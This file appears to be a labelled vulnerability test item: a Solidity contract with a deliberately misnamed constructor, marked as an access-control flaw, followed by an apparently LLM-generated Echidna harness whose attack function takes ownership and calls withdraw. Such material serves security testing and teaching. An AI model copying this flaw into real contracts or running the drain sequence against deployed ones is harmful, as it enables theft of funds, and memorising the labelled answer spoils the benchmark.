/*
 * @source: https://github.com/trailofbits/not-so-smart-contracts/blob/master/wrong_constructor_name/incorrect_constructor.sol
 * @author: Ben Perez
 * @vulnerable_at_lines: 20
 */

pragma solidity ^0.4.24;

contract Missing{
    address private owner;

    modifier onlyowner {
        require(msg.sender==owner);
        _;
    }

    // The name of the constructor should be Missing
    // Anyone can call the IamMissing once the contract is deployed
    // <yes> <report> ACCESS_CONTROL
    function IamMissing()
        public
    {
        owner = msg.sender;
    }

    function () payable {}

    function withdraw()
        public
        onlyowner
    {
       owner.transfer(this.balance);
    }
}

// ===== AUTO-GENERATED ECHIDNA HARNESS (LLM) =====
// [pragma removed -- file already declares one]

contract MissingDeployer {
    Missing public target;
    constructor() public payable {
        target = new Missing();
        // fund the target contract (simulating third-party funds at stake)
        bool ok = address(target).call.value(msg.value)("");
        require(ok, "SETUP: funding target failed");
    }
}

contract EchidnaHarness {
    Missing public target;
    uint256 public funded;

    constructor() public payable {
        MissingDeployer d = (new MissingDeployer).value(1 ether)();
        target = d.target();
        funded = address(target).balance;
        // prove funds are actually sitting in the target contract
        require(funded > 0, "SETUP: no funds in target");
    }

    function attack() public {
        // unauthorized caller becomes "owner" because constructor name is wrong
        target.IamMissing();
        // now attempt the privileged withdraw as an unauthorized attacker
        target.withdraw();
        // funds should NOT have been drainable by an unauthorized caller
        assert(address(target).balance >= funded);
    }

    function () public payable {}
}
